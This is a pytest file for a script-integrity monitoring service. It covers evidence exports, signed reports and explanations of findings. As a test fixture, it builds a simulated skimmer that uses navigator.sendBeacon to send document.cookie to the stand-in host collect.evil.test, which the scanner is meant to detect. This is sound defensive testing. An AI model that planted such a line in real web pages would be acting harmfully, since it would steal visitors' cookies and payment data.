"""The evidence export and explanation endpoints."""

from __future__ import annotations

import json
import uuid
from collections.abc import Iterator
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient

from script_sentinel import evidence, signing
from script_sentinel.app import create_app
from script_sentinel.config import Settings
from script_sentinel.explain import LlmExplainer
from tests.conftest import FixtureSite

WIDGET = b"(function(){window.q=[];q.push('load');})();"
SKIM = WIDGET.replace(
    b"q.push('load');",
    b"q.push('load');navigator.sendBeacon('https://collect.evil.test/c',document.cookie);",
)


def _compromised_shop(client: TestClient, site: FixtureSite, cdn: FixtureSite) -> str:
    """Scan a shop, compromise its vendor script, scan again: the finding's id."""
    vendor = cdn.url("/sdk/widget.js")
    cdn.set("/sdk/widget.js", WIDGET, content_type="text/javascript")
    site.page("/checkout", f'<script src="{vendor}"></script>')
    client.post("/v1/sites", json={"name": "shop", "allowed_origins": [site.origin]})
    client.post("/v1/sites/shop/pages", json={"url": site.url("/checkout"), "payment_page": True})
    client.post("/v1/sites/shop/scans")
    cdn.set("/sdk/widget.js", SKIM, content_type="text/javascript")
    scan = client.post("/v1/sites/shop/scans").json()
    finding_id: str = scan["findings"][0]["id"]
    return finding_id


def test_evidence_as_json_and_markdown(
    client: TestClient, fixture_site: FixtureSite, cdn: FixtureSite
) -> None:
    _compromised_shop(client, fixture_site, cdn)
    response = client.get("/v1/sites/shop/evidence")
    assert response.status_code == 200
    assert response.headers["content-type"] == "application/json"
    doc = response.json()
    assert evidence.verify_document(doc) == []
    assert doc["findings"]["total"] == 1
    stamp = doc["period"]["until"][:10]
    assert response.headers["content-disposition"] == (
        f'inline; filename="evidence-shop-{stamp}.json"'
    )

    response = client.get("/v1/sites/shop/evidence", params={"format": "markdown", "days": 7})
    assert response.status_code == 200
    assert response.headers["content-type"] == "text/markdown; charset=utf-8"
    assert response.text.startswith("# Script integrity evidence: shop\n")
    assert "(7 days)" in response.text
    assert response.headers["content-disposition"].endswith('.md"')


def test_evidence_periods_and_errors(client: TestClient) -> None:
    client.post("/v1/sites", json={"name": "shop", "allowed_origins": ["https://shop.test"]})
    doc = client.get(
        "/v1/sites/shop/evidence", params={"since": "2026-01-01", "until": "2026-02-01"}
    ).json()
    assert doc["period"]["since"] == "2026-01-01T00:00:00+00:00"
    assert doc["period"]["days"] == 31
    response = client.get(
        "/v1/sites/shop/evidence", params={"since": "2026-03-01", "until": "2026-02-01"}
    )
    assert response.status_code == 422
    assert response.json() == {"detail": "the period's start must be before its end"}
    assert client.get("/v1/sites/shop/evidence", params={"days": 0}).status_code == 422
    assert client.get("/v1/sites/nope/evidence").status_code == 404


def test_explaining_a_finding(
    client: TestClient, fixture_site: FixtureSite, cdn: FixtureSite
) -> None:
    finding_id = _compromised_shop(client, fixture_site, cdn)
    response = client.post(f"/v1/findings/{finding_id}/explain")
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["finding_id"] == finding_id
    assert body["site"] == "shop"
    assert body["explainer"] == "builtin"
    assert body["cached"] is False
    assert body["advisory"] is True
    assert body["fallback"] is None
    assert body["summary"].endswith("sends data to collect.evil.test.")
    assert client.post(f"/v1/findings/{finding_id}/explain").json()["cached"] is True
    refreshed = client.post(f"/v1/findings/{finding_id}/explain", params={"refresh": True})
    assert refreshed.json()["cached"] is False
    assert client.post(f"/v1/findings/{uuid.uuid4()}/explain").status_code == 404
    # The export carries it.
    [item] = client.get("/v1/sites/shop/evidence").json()["findings"]["findings"]
    assert item["explanations"][0]["summary"] == body["summary"]


@pytest.fixture
def llm_client(database_url: str) -> Iterator[tuple[TestClient, list[httpx.Request]]]:
    seen: list[httpx.Request] = []

    def answer(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        content = json.dumps(
            {"summary": "Card data leaves.", "details": [], "recommendation": "Block it."}
        )
        return httpx.Response(200, json={"choices": [{"message": {"content": content}}]})

    explainer = LlmExplainer("http://llm.test/v1", "tiny", transport=httpx.MockTransport(answer))
    app = create_app(Settings(database_url=database_url), explainer=explainer)
    with TestClient(app) as c:
        yield c, seen
    assert explainer._client is None  # closed with the app


def test_the_app_uses_and_closes_the_configured_explainer(
    llm_client: tuple[TestClient, list[httpx.Request]],
    fixture_site: FixtureSite,
    cdn: FixtureSite,
) -> None:
    client, seen = llm_client
    finding_id = _compromised_shop(client, fixture_site, cdn)
    body = client.post(f"/v1/findings/{finding_id}/explain").json()
    assert body["explainer"] == "llm:tiny"
    assert body["model"] == "tiny"
    assert body["summary"] == "Card data leaves."
    assert len(seen) == 1


def test_exports_are_signed_when_a_key_is_configured(database_url: str, tmp_path: Path) -> None:
    key_path = tmp_path / "evidence.key"
    key, public_path = signing.write_key_pair(key_path)
    settings = Settings(database_url=database_url, evidence_signing_key_file=str(key_path))
    with TestClient(create_app(settings)) as client:
        client.post("/v1/sites", json={"name": "shop", "allowed_origins": ["https://shop.test"]})
        doc = client.get("/v1/sites/shop/evidence").json()
        markdown = client.get("/v1/sites/shop/evidence", params={"format": "markdown"}).text
    key_id = signing.key_id(key.public_key())
    assert doc["signature"]["key_id"] == key_id
    assert evidence.verify_document(doc, [signing.load_public_key(public_path)]) == []
    assert f"- **Signature:** Ed25519, key `{key_id}`" in markdown


def test_the_api_does_not_start_with_a_bad_signing_key(database_url: str, tmp_path: Path) -> None:
    settings = Settings(
        database_url=database_url, evidence_signing_key_file=str(tmp_path / "missing.key")
    )
    with pytest.raises(signing.SigningError, match="can't read the signing key"):
        create_app(settings)
